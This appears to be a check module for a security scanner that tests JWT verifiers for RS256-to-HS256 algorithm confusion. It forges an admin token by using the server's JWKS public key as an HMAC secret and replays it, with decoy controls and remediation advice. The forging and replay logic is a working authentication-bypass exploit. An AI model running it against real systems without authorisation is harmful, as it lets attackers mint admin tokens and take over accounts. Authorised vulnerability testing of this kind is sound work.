'use strict';

/**
 * NEXUS-BOUNTY :: JWT algorithm confusion (RS256 -> HS256)
 * ---------------------------------------------------------------------------
 * The bug is a verification path that trusts the token's own `alg` header. A
 * server that signs with RS256 but accepts HS256 will verify the signature
 * with the *public* key as an HMAC secret — and the public key is, by
 * definition, public. The JWKS endpoint (or the certificate, or the login
 * page) hands the attacker everything needed to sign their own admin token.
 *
 * Why this is strictly better than `alg:none`: `alg:none` is blocked by every
 * modern library and by most WAFs. Algorithm confusion survives `none`
 * filtering, because the token is properly signed — just with the wrong class
 * of key.
 *
 * Controls:
 *   - the token endpoint must issue an RS256 token; if it issues HS256 the
 *     premise is wrong and the run stops instead of testing nonsense;
 *   - the forged token must be rejected when the server does *not* accept
 *     HS256 (a 401 is the clean negative, and the run reports it as such);
 *   - the baseline read as the legitimate user is recorded, so "accepted"
 *     is measured against a real denial (403 for a non-admin), not a 200
 *     that everything gets.
 */

const crypto = require('node:crypto');
const util = require('../util');

module.exports = {
  id: 'jwt-alg-confusion',
  name: 'JWT algorithm confusion (RS256 to HS256)',
  category: 'API',
  severity: 'Critical',
  description:
    'Fetches an RS256 token and the JWKS document, imports the server\'s public key as an HMAC secret, re-signs the token as HS256 with an elevated role, and replays it. Acceptance means the verifier trusts the token\'s alg header, so anyone who can read the public key can mint admin tokens.',
  tags: ['jwt', 'auth-bypass', 'crypto', 'api'],
  params: [
    { name: 'tokenPath', label: 'Token endpoint', default: '/jwt-rs/token', placeholder: '/api/token' },
    { name: 'jwksPath', label: 'JWKS / cert endpoint', default: '/jwt-rs/jwks', placeholder: '/.well-known/jwks.json' },
    { name: 'adminPath', label: 'Protected endpoint', default: '/jwt-rs/admin', placeholder: '/api/admin' },
    { name: 'roleField', label: 'Role claim', default: 'role' },
    { name: 'adminValue', label: 'Admin value', default: 'admin' },
    { name: 'publicKeyPem', label: 'Public key PEM', type: 'textarea', default: '', help: 'Optional: paste the PEM/cert directly when there is no JWKS endpoint' },
  ],

  async run(ctx) {
    const tokenPath = String(ctx.params.tokenPath || '/jwt-rs/token');
    const jwksPath = String(ctx.params.jwksPath || '/jwt-rs/jwks');
    const adminPath = String(ctx.params.adminPath || '/jwt-rs/admin');
    const roleField = String(ctx.params.roleField || 'role');
    const adminValue = String(ctx.params.adminValue || 'admin');

    const tokenRes = await ctx.http(tokenPath);
    if (!tokenRes.ok) { ctx.log(`token request failed: ${tokenRes.error}`); return; }
    const match = /eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+/.exec(String(tokenRes.body || ''));
    if (!match) { ctx.log('no signed JWT in the token response'); return; }
    const decoded = util.decodeJwt(match[0]);
    if (!decoded) { ctx.log('the token did not decode; not a JWT endpoint'); return; }

    const alg = String(decoded.header.alg || '').toUpperCase();
    ctx.log(`legit token alg=${alg || '-'} kid=${decoded.header.kid || '-'}`);
    if (alg !== 'RS256' && alg !== 'RS384' && alg !== 'RS512') {
      ctx.log(`token endpoint signed with ${alg || 'no alg'}, not an asymmetric algorithm: confusion is not the right hypothesis here`);
      return;
    }

    /* The public key comes from a PEM the operator supplied, or from JWKS. */
    let publicKey = String(ctx.params.publicKeyPem || '').trim();
    let keySource = publicKey ? 'operator-supplied PEM' : '';
    if (!publicKey) {
      const jwksRes = await ctx.http(jwksPath);
      if (!jwksRes.ok || jwksRes.status !== 200) {
        ctx.log(`JWKS fetch failed (${jwksRes.status || jwksRes.error}); pass publicKeyPem instead`);
        return;
      }
      let doc;
      try { doc = JSON.parse(jwksRes.body); } catch (_) { ctx.log('JWKS is not JSON'); return; }
      const keys = Array.isArray(doc.keys) ? doc.keys : [];
      const rsa = keys.find((key) => String(key.kty).toUpperCase() === 'RSA' && key.n && key.e);
      if (!rsa) { ctx.log(`${keys.length} JWKS key(s), none usable as an RSA public key`); return; }
      try {
        const keyObject = crypto.createPublicKey({
          key: { kty: 'RSA', n: rsa.n, e: rsa.e },
          format: 'jwk',
        });
        publicKey = keyObject.export({ type: 'spki', format: 'pem' });
        keySource = `JWKS kid=${rsa.kid || '-'}`;
      } catch (err) {
        ctx.log(`could not import the JWKS key: ${err.message}`);
        return;
      }
    }
    ctx.log(`public key material: ${keySource} (${publicKey.length} bytes)`);

    /* Baseline: what a *user* token gets. This is the denial we must be able
       to tell apart from a confused-accept. */
    const legitimate = await ctx.http(adminPath, {
      headers: { Authorization: `Bearer ${match[0]}` },
    });
    ctx.log(`legit user token → ${legitimate.status} on ${adminPath}`);

    /* The forged token: same claims, elevated role, alg flipped to HS256, and
       signed with the public key PEM as the HMAC secret. */
    const forged = util.signHs256(
      { ...decoded.payload, [roleField]: adminValue },
      publicKey,
      { alg: 'HS256', typ: 'JWT', ...(decoded.header.kid ? { kid: decoded.header.kid } : {}) },
    );

    const confused = await ctx.http(adminPath, {
      headers: { Authorization: `Bearer ${forged}` },
    });
    if (!confused.ok) { ctx.log(`forged request failed: ${confused.error}`); return; }
    const body = String(confused.body || '');
    const denied = confused.status === 401
      || confused.status === 403
      || /invalid signature|bad signature|signature verification failed|alg(?:orithm)? (?:not allowed|mismatch|confusion)/i.test(body);
    ctx.log(`HS256-with-public-key → ${confused.status} accepted=${!denied}`);

    if (denied) {
      /* Clean negative. Say so, because "not vulnerable to confusion" is a
         result an operator needs to record. The control is still recorded: the
         rejection here IS the control observation, and an experiment with no
         control_ref would force a manual-confirmation on a clean negative. */
      ctx.control('control:confused-token-rejected');
      ctx.log(`verifier rejected the confused token (${confused.status}); algorithm confusion is not present on this endpoint`);
      return;
    }

    /* Control: the same forged payload signed with a secret the server cannot
       know must be rejected. If it is accepted too, the endpoint is not
       verifying signatures at all and the finding is a different (worse) bug. */
    const decoy = util.signHs256(
      { ...decoded.payload, [roleField]: adminValue },
      crypto.randomBytes(32).toString('hex'),
      { alg: 'HS256', typ: 'JWT' },
    );
    const decoyRes = await ctx.http(adminPath, {
      headers: { Authorization: `Bearer ${decoy}` },
    });
    const decoyAccepted = decoyRes.ok && decoyRes.status < 300
      && !/invalid|unauthorized|forbidden|bad signature/i.test(String(decoyRes.body || ''));
    if (decoyAccepted) {
      ctx.log('control: a token signed with an unknown secret was ALSO accepted - the verifier ignores signatures entirely');
      ctx.control('control:unrelated-token-also-accepted');
      ctx.finding({
        severity: 'Critical',
        title: 'JWT signature not verified at all (any forged token accepted)',
        endpoint: decoyRes.url,
        payload: 'alg:HS256 + random secret',
        confidence: 'confirmed',
        evidence: {
          legitUserToken: legitimate.status,
          forgedStatus: confused.status,
          decoyStatus: decoyRes.status,
          note: 'A random-key HS256 token reached the protected response, which is a stronger finding than algorithm confusion.',
          sample: String(decoyRes.body || '').slice(0, 400),
        },
        remediation: 'Verify the signature with the algorithm the key type dictates, and pin the expected alg per key; never derive the algorithm from the token header.',
      });
      return;
    }

    /* The decoy was REJECTED, which is what makes the confusion claim specific:
       the endpoint does verify signatures, this token simply verified with a key
       anyone can read. Naming it here is what turns a structural control into a
       recorded control_ref - this template ran the decoy and never declared it. */
    ctx.control('control:random-secret-token-rejected');

    ctx.finding({
      severity: 'Critical',
      title: `JWT algorithm confusion: HS256 token signed with the public key accepted (${adminValue})`,
      endpoint: confused.url,
      payload: 'alg:HS256 + public key as HMAC secret',
      confidence: 'confirmed',
      evidence: {
        legitAlg: alg,
        legitUserTokenStatus: legitimate.status,
        forgedStatus: confused.status,
        keySource,
        decoyRejected: decoyRes.status || decoyRes.error,
        role: adminValue,
        sample: body.slice(0, 400),
      },
      note:
        'Reproduce: take the server public key (JWKS n/e -> SPKI PEM), sign {alg:"HS256"} with it as an HMAC secret, '
        + 'and send it to the protected route. The server verified the token with a key everyone can read.',
      remediation:
        'Pin the algorithm to the key type: an RSA key may only verify RS*, an EC key only ES*. Reject any token whose '
        + 'alg differs from the key\'s expected algorithm, and never use key material as an HMAC secret.',
    });
  },
};